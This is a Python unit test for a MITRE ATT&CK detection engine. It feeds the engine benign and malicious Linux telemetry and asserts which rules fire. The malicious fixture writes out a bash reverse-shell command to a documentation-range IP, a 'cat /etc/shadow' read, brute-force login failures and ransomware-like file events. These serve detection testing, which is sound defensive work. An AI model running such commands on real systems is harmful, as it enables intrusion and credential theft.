"""Unit tests for MITRE ATT&CK DetectionEngine over Linux CLI and PCAP batches."""

from __future__ import annotations

from pathlib import Path

from cesm.database import Database
from cesm.detection.engine import DetectionEngine
from cesm.models import AuthEvent, FileIntegrityEvent, ProcessEntry, SocketEntry, TelemetryBatch


def test_detection_engine_triggers_and_benign_baseline(tmp_path: Path) -> None:
    db = Database(tmp_path / "det.db")
    engine = DetectionEngine(db)

    # Benign telemetry (including multiple normal HTTPS/DNS sockets) should produce 0 alerts
    benign = TelemetryBatch(
        hostname="clean-host",
        os_name="Linux",
        ip_address="10.0.0.10",
        processes=[ProcessEntry(pid=100, ppid=1, user="root", name="sshd", parent_name="systemd", cmdline="/usr/sbin/sshd -D")],
        sockets=[
            SocketEntry(protocol="TCP", state="LISTEN", local_addr="0.0.0.0", local_port=22, pid=100, process_name="sshd"),
            *[
                SocketEntry(protocol="TCP", state="ESTABLISHED", local_addr="10.0.0.10", local_port=51000 + i, remote_addr=f"93.184.216.{10+i}", remote_port=443, pid=200, process_name="curl")
                for i in range(10)
            ],
        ],
        auth_events=[AuthEvent(username="ops", source_ip="10.0.0.2", outcome="SUCCESS")],
        file_events=[FileIntegrityEvent(path="/etc/passwd", event_type="BASELINE", sha256="1111" * 16, size_bytes=1200)],
    )
    assert engine.evaluate_batch("agt-clean", benign) == []

    # Malicious telemetry triggers multiple MITRE ATT&CK rules
    malicious = TelemetryBatch(
        hostname="infected-host",
        os_name="Linux",
        ip_address="10.0.0.99",
        processes=[
            ProcessEntry(
                pid=900,
                ppid=500,
                user="www-data",
                name="bash",
                parent_name="nginx",
                cmdline="bash -i >& /dev/tcp/198.51.100.44/4444 0>&1",
                deleted_binary=True,
            ),
            ProcessEntry(
                pid=905,
                ppid=900,
                user="root",
                name="cat",
                cmdline="cat /etc/shadow",
            ),
        ],
        sockets=[
            SocketEntry(
                protocol="TCP",
                state="ESTAB",
                local_addr="10.0.0.99",
                local_port=51234,
                remote_addr="198.51.100.44",
                remote_port=4444,
                pid=900,
                process_name="bash",
            )
        ],
        auth_events=[AuthEvent(username="root", source_ip="203.0.113.99", outcome="FAILURE") for _ in range(6)],
        file_events=[
            FileIntegrityEvent(path="/etc/crontab", event_type="MODIFIED", sha256="2222" * 16, size_bytes=400, entropy=4.5),
            FileIntegrityEvent(path="/srv/data/db.sqlite.locked", event_type="CREATED", sha256="3333" * 16, size_bytes=1024, entropy=7.89),
        ],
    )
    alerts = engine.evaluate_batch("agt-inf", malicious)
    rule_ids = {a["rule_id"] for a in alerts}
    assert {"RULE-001", "RULE-002", "RULE-003", "RULE-004", "RULE-006", "RULE-007", "RULE-008", "RULE-009", "RULE-010"} <= rule_ids

    # Disabling RULE-001 suppresses it cleanly
    db.execute("UPDATE detection_rules SET enabled = 0 WHERE rule_id = 'RULE-001'")
    alerts_after = engine.evaluate_batch("agt-inf2", malicious)
    assert "RULE-001" not in {a["rule_id"] for a in alerts_after}
    db.close()
